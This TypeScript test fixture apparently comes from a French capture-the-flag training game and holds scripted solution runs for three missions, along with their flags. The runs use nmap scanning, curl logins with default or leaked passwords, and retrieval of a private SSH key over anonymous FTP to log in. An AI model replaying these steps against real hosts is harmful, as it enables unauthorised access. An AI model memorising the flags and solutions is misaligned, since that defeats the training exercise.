import type { RunAction } from "@/engine/game/runActions";

/** Parties d'exemple des missions 0 à 2 (tests du rejeu serveur). */
export const cmd = (line: string): RunAction => ({ type: "cmd", line });
export const hint: RunAction = { type: "hint" };

export const INITIATION_SOLUTION: RunAction[] = [
  cmd("cat mission.txt"),
  cmd("nmap 10.10.0.10"),
  cmd("curl http://10.10.0.10/"),
  cmd('curl -d "user=webadmin&pass=Pixel2024!" http://10.10.0.10/login'),
  cmd("submit CYBERLAB{premier_contact_reussi}"),
];

const BOULANGERIE_LOGIN = "http://10.10.1.10/gestion/connexion.php";

export const EXAMPLE_RUNS: [string, RunAction[]][] = [
  ["initiation", INITIATION_SOLUTION],
  ["initiation", [hint, ...INITIATION_SOLUTION.slice(0, 3)]],
  [
    "boulangerie",
    [
      cmd("curl http://10.10.1.10/gestion/LISEZMOI.txt"),
      cmd(`curl -d "identifiant=admin&motdepasse=admin123" ${BOULANGERIE_LOGIN}`),
      cmd("submit CYBERLAB{fournil_grand_ouvert}"),
    ],
  ],
  [
    "boulangerie",
    [
      cmd("curl http://10.10.1.10/sauvegardes/site-config.bak"),
      cmd(`curl -d "identifiant=martin&motdepasse=Chouquette1987" ${BOULANGERIE_LOGIN}`),
      cmd("submit CYBERLAB{fournil_grand_ouvert}"),
    ],
  ],
  [
    "serveur-oublie",
    [
      hint,
      cmd("nmap -sV 10.10.3.10 > scan.txt"),
      cmd("ftp 10.10.3.10"),
      cmd("anonymous"),
      cmd("moi@kali"),
      cmd("get pub/old/deploy_id_ed25519"),
      cmd("bye"),
      cmd("ssh -i deploy_id_ed25519 deploy@10.10.3.10"),
      cmd("yes"),
      cmd("ls -la > liste.txt"),
      cmd("cat flag.txt"),
      cmd("exit"),
      cmd("submit CYBERLAB{cle_sous_le_paillasson}"),
    ],
  ],
  [
    "serveur-oublie",
    [
      cmd("ftp 10.10.3.10"),
      cmd("anonymous"),
      cmd("x"),
      cmd("get pub/notes-migration.txt"),
      cmd("quit"),
      cmd("ssh deploy@srv-sauvegarde.local"),
      cmd("yes"),
      cmd("Deploy2023!"),
      cmd("cat flag.txt"),
      cmd("submit CYBERLAB{cle_sous_le_paillasson}"),
    ],
  ],
];
